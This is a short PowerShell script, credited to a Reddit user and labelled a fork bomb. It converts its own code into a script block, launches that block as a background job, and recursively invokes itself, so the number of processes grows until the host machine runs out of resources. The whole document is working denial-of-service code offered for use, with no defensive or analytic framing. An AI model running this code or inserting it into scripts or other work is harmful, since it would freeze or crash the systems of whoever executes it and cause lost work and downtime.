# A fork bomb made by u/teejaded on Reddit (Thank you)

$fork_bomb = {
    param($str)

    # Convert str to executable code. This was automatically converted to a string during Start-Job
    $script_block = [ScriptBlock]::Create($str)

    # Fork a Job of this code
    Start-Job $script_block -ArgumentList "$str"

    # Recurse
    Invoke-Command -ScriptBlock $script_block -ArgumentList "$str"
}

# Launch
Invoke-Command -ScriptBlock $fork_bomb -ArgumentList $fork_bomb